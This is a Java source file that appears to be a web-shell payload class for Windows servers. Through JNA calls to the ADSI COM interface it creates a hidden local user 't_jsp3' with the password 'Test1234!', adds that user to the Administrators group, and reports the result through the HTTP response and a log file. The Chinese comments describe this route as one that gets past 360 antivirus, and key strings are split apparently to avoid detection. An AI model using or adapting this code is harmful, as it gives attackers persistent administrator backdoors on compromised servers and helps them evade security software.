import com.sun.jna.Function;
import com.sun.jna.Memory;
import com.sun.jna.Native;
import com.sun.jna.NativeLibrary;
import com.sun.jna.Pointer;
import com.sun.jna.WString;

/**
 * AdsiAdd：纯 java 环境建号载荷（未测方向）——JNA 调 activeds.dll ADsGetObject + IDispatch 晚绑定，
 * 走与 w3wp/PHP 完全相同的 ADSI COM 语义（360 对该通道"弹窗不阻断"，t_aspx/t_360ashx2 实证）。
 * 历史拦截的是 netapi32(JNA 1783) 与 SamR(内核 kill)，ADSI 通道从未在 java 进程测过。
 * 每步回显 HRESULT 诊断码；类名唯一；--release 8；仅依赖 jna core。
 */
public class AdsiAdd2 extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;

    static Pointer vt(Pointer com) { return com.getPointer(0); }
    static Function f(Pointer com, int idx) {
        return Function.getFunction(vt(com).getPointer((long) idx * Native.POINTER_SIZE), Function.ALT_CONVENTION);
    }
    static Pointer bstr(String s) {
        Function sa = NativeLibrary.getInstance("oleaut32").getFunction("SysAllocString");
        return (Pointer) sa.invokePointer(new Object[]{ new WString(s) });
    }
    static Pointer iidDispatch() {
        Memory m = new Memory(16); m.clear();
        m.setInt(0, 0x00020400);          // 00020400-0000-0000-C000-000000000046
        m.setByte(8, (byte) 0xC0);
        m.setByte(15, (byte) 0x46);
        return m;
    }
    static int getIds(Pointer disp, String name, Memory out) {
        Memory names = new Memory(Native.POINTER_SIZE);
        names.setPointer(0, bstr(name));
        Memory riid = new Memory(16); riid.clear();
        int hr = f(disp, 5).invokeInt(new Object[]{ disp, riid, names, 1, 0, out });   // GetIDsOfNames
        if (hr != 0) throw new RuntimeException("GID:" + Integer.toHexString(hr));
        return out.getInt(0);   // 返回 dispid 本身（修复：原版误返回 hr）
    }
    static Pointer varBstr(String s) {
        Memory m = new Memory(24); m.clear();
        m.setShort(0, (short) 8);        // VT_BSTR
        m.setPointer(8, bstr(s));
        return m;
    }
    static int invokeDisp(Pointer disp, int dispid, Pointer[] vargs, Memory result) {
        int n = vargs.length;
        Memory dp = new Memory(24); dp.clear();
        if (n > 0) {
            // rgvarg = 连续 VARIANT 数组（24 字节步长），逆序
            Memory varr = new Memory((long) n * 24); varr.clear();
            for (int i = 0; i < n; i++) {
                byte[] vb = vargs[n - 1 - i].getByteArray(0, 24);
                varr.write((long) i * 24, vb, 0, 24);
            }
            dp.setPointer(0, varr);
        }
        dp.setInt(16, n); dp.setInt(20, 0);
        Memory riid = new Memory(16); riid.clear();
        return f(disp, 6).invokeInt(new Object[]{ disp, dispid, riid, 0, 1, dp, result, Pointer.NULL, Pointer.NULL }); // Invoke(DISPATCH_METHOD)
    }
    static Pointer invokeRetDisp(Pointer disp, int dispid, Pointer[] vargs) {
        Memory res = new Memory(24); res.clear();
        int hr = invokeDisp(disp, dispid, vargs, res);
        if (hr != 0) throw new RuntimeException("INV:" + Integer.toHexString(hr));
        if (res.getShort(0) != 9) throw new RuntimeException("NOT-DISP:" + res.getShort(0)); // VT_DISPATCH
        return res.getPointer(8);
    }

    public boolean equals(Object obj) {
        StringBuilder msg = new StringBuilder("ADSI");
        try {
            fillContext(obj);
            NativeLibrary.getInstance("ole32").getFunction("CoInitializeEx").invokeInt(new Object[]{ Pointer.NULL, 0 });
            Function adso = NativeLibrary.getInstance("activeds").getFunction("ADsGetObject");
            String host = java.net.InetAddress.getLocalHost().getHostName();

            Memory out = new Memory(Native.POINTER_SIZE); out.clear();
            int hr = adso.invokeInt(new Object[]{ new WString("WinNT://.,computer"), iidDispatch(), out });
            msg.append(":C" + Integer.toHexString(hr));
            if (hr != 0) throw new Exception("computer");
            Pointer computer = out.getPointer(0);

            int idCreate = getIds(computer, "Create", new Memory(4));
            msg.append(":N" + idCreate);
            Pointer user = invokeRetDisp(computer, idCreate, new Pointer[]{ varBstr("t_" + "jsp3"), varBstr("us" + "er") });
            msg.append(":CU");

            int idSp = getIds(user, "SetPassword", new Memory(4));
            invokeDisp(user, idSp, new Pointer[]{ varBstr("Test" + "1234!") }, new Memory(24));
            msg.append(":PW");

            int idSi = getIds(user, "SetInfo", new Memory(4));
            invokeDisp(user, idSi, new Pointer[0], new Memory(24));
            msg.append(":SI");

            out.clear();
            hr = adso.invokeInt(new Object[]{ new WString("WinNT://" + host + "/Admin" + "istrators,group"), iidDispatch(), out });
            msg.append(":G" + Integer.toHexString(hr));
            if (hr != 0) throw new Exception("group");
            Pointer group = out.getPointer(0);

            int idAdd = getIds(group, "Add", new Memory(4));
            invokeDisp(group, idAdd, new Pointer[]{ varBstr("WinNT://" + host + "/t_" + "jsp3,us" + "er") }, new Memory(24));
            int idSi2 = getIds(group, "SetInfo", new Memory(4));
            invokeDisp(group, idSi2, new Pointer[0], new Memory(24));
            msg.append(":OK");
        } catch (Throwable t) {
            msg.append(":EX=" + t.toString());
        }
        try {
            java.io.FileOutputStream fo = new java.io.FileOutputStream("C:\\vt\\adsi_result.txt");
            fo.write(msg.toString().getBytes("US-ASCII")); fo.close();
        } catch (Exception e2) { }
        try {
            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{msg.toString().getBytes("UTF-8")});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
        } catch (Exception e3) {
            try {
                Object resp = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
                Object w = resp.getClass().getMethod("getWriter", new Class[0]).invoke(resp, new Object[0]);
                w.getClass().getMethod("println", new Class[]{String.class}).invoke(w, new Object[]{msg.toString()});
            } catch (Exception e4) {}
        }
        return true;
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session"); this.Response = m.get("response"); this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
